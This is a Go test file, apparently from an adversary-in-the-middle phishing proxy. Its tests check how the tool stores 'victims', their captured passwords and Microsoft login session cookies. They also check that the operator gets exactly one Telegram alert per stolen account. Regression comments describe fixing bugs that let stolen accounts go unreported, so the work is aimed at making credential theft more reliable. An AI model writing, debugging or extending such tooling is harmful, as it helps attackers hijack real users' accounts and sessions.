package proxy

import (
	"testing"
	"time"
)

// One capture is one alert. The completion marker lands on the auth host and
// then again from the app bootstrap, so MarkComplete gets called repeatedly for
// the same session.
func TestRepeatedCompletionAlertsOnce(t *testing.T) {
	ds := NewDataStore("", nil)
	ds.UpsertCredential("v1", "a@example.com", "pw", nil, "", "", "", "ph")

	v := ds.victims["v1"]
	ds.MarkComplete(v)
	if v.ReportedEpoch != v.Epoch+1 {
		t.Fatalf("ReportedEpoch = %d, want %d", v.ReportedEpoch, v.Epoch+1)
	}
	if got := ds.gen["v1"]; got != 1 {
		t.Fatalf("gen = %d, want 1", got)
	}

	ds.MarkComplete(v)
	ds.MarkComplete(v)
	if got := ds.gen["v1"]; got != 1 {
		t.Fatalf("gen = %d after repeats, want 1", got)
	}
}

// A different account signing in on the same browser is a second capture and
// has to alert. Regression: the persisted ReportedEpoch used to survive the
// identity change and swallow the second account silently.
func TestSecondIdentityOnSameVictimAlertsAgain(t *testing.T) {
	ds := NewDataStore("", nil)
	ds.UpsertCredential("v1", "first@example.com", "pw1", nil, "", "", "", "ph")

	v := ds.victims["v1"]
	ds.MarkComplete(v)
	if got := ds.gen["v1"]; got != 1 {
		t.Fatalf("first capture gen = %d, want 1", got)
	}

	ds.UpsertCredential("v1", "second@example.com", "pw2", nil, "", "", "", "ph")

	if v.Username != "second@example.com" {
		t.Fatalf("username = %q, want second@example.com", v.Username)
	}
	if v.Epoch != 1 {
		t.Fatalf("epoch = %d after identity change, want 1", v.Epoch)
	}
	if v.ReportedEpoch != 0 {
		t.Fatalf("ReportedEpoch = %d after identity change, want 0", v.ReportedEpoch)
	}

	ds.MarkComplete(v)
	if got := ds.gen["v1"]; got != 2 {
		t.Fatalf("second capture gen = %d, want 2", got)
	}
}

// Same account, same record: the epoch does not move and nothing re-alerts.
func TestSameIdentityDoesNotBumpEpoch(t *testing.T) {
	ds := NewDataStore("", nil)
	ds.UpsertCredential("v1", "a@example.com", "pw", nil, "", "", "", "ph")
	ds.UpsertCredential("v1", "a@example.com", "pw", nil, "", "", "", "ph")

	if v := ds.victims["v1"]; v.Epoch != 0 {
		t.Fatalf("epoch = %d, want 0", v.Epoch)
	}
}

// The same account signing in again after its capture was already reported is
// a fresh capture and must alert again. Regression: the old ReportedEpoch
// swallowed the second sign-in silently.
func TestSameIdentitySecondSignInAlertsAgain(t *testing.T) {
	ds := NewDataStore("", nil)
	ds.UpsertCredential("v1", "a@example.com", "pw1", nil, "", "", "", "ph")
	v := ds.victims["v1"]
	ds.MarkComplete(v)
	if got := ds.gen["v1"]; got != 1 {
		t.Fatalf("first capture gen = %d, want 1", got)
	}

	// A fresh password POST for the same account.
	ds.UpsertCredential("v1", "a@example.com", "pw2", nil, "", "", "", "ph")
	if v.Epoch != 1 {
		t.Fatalf("epoch = %d after re-sign-in, want 1", v.Epoch)
	}
	if v.ReportedEpoch != 0 {
		t.Fatalf("ReportedEpoch = %d after re-sign-in, want 0", v.ReportedEpoch)
	}
	ds.MarkComplete(v)
	if got := ds.gen["v1"]; got != 2 {
		t.Fatalf("second capture gen = %d, want 2", got)
	}

	// The username-only POST that precedes the password must not bump again.
	ds.UpsertCredential("v1", "a@example.com", "", nil, "", "", "", "ph")
	if v.Epoch != 1 {
		t.Fatalf("username-only POST bumped epoch to %d", v.Epoch)
	}
}

// A visitor who only produced cookies (anonymous record) completes and reports.
// The real sign-in that follows on the same browser is a fresh capture and must
// alert too. Regression: the anonymous record's ReportedEpoch swallowed it and
// the operator never got the Telegram alert for the named account.
func TestAnonymousCookiesThenSignInAlerts(t *testing.T) {
	ds := NewDataStore("", nil)
	ds.UpsertSession("v1", "login.microsoftonline.com", "ESTSAUTHPERSISTENT", "tok", "", "ph", time.Time{})

	v := ds.victims["v1"]
	ds.MarkComplete(v)
	if got := ds.gen["v1"]; got != 1 {
		t.Fatalf("anonymous capture gen = %d, want 1", got)
	}

	ds.UpsertCredential("v1", "joshua@example.com", "pw", nil, "", "", "", "ph")
	if v.Epoch != 1 {
		t.Fatalf("epoch = %d after sign-in on anonymous record, want 1", v.Epoch)
	}
	if v.ReportedEpoch != 0 {
		t.Fatalf("ReportedEpoch = %d after sign-in, want 0", v.ReportedEpoch)
	}
	ds.MarkComplete(v)
	if got := ds.gen["v1"]; got != 2 {
		t.Fatalf("named capture gen = %d, want 2", got)
	}
}

// A sign-in that completes while the username is still missing (cookie-only
// record) must not burn the alert slot: if the username arrives after the
// quiet window has already fired, the next MarkComplete has to alert once.
// Regression: deliver returned on the empty username and left ReportedEpoch
// set, so the real capture never reached Telegram at all.
func TestAnonymousCookieThenLateUsernameAlerts(t *testing.T) {
	ds := NewDataStore("", nil)
	ds.UpsertSession("v1", "login.microsoftonline.com", "ESTSAUTHPERSISTENT", "tok", "", "ph", time.Time{})
	ds.MarkComplete(ds.victims["v1"])
	// deliver runs after captureQuiet; call it directly so the test does not
	// sit through the 3s timer.
	ds.deliver("v1", ds.gen["v1"])

	v := ds.victims["v1"]
	if v.ReportedEpoch != 0 {
		t.Fatalf("anonymous deliver left ReportedEpoch = %d, want 0", v.ReportedEpoch)
	}
	if ds.alertedKeys["v1#0"] {
		t.Fatal("anonymous deliver left the alert key set")
	}
	if !v.Complete {
		t.Fatal("completion cookie should still have marked the record complete")
	}

	// The username arrives late — the completion cookie is already there, so
	// the capture is now real and must alert exactly once.
	ds.UpsertCredential("v1", "late@example.com", "pw", nil, "", "", "", "ph")
	ds.MarkComplete(v)
	if got := ds.gen["v1"]; got != 2 {
		t.Fatalf("late-username capture did not alert (gen = %d, want 2)", got)
	}
}
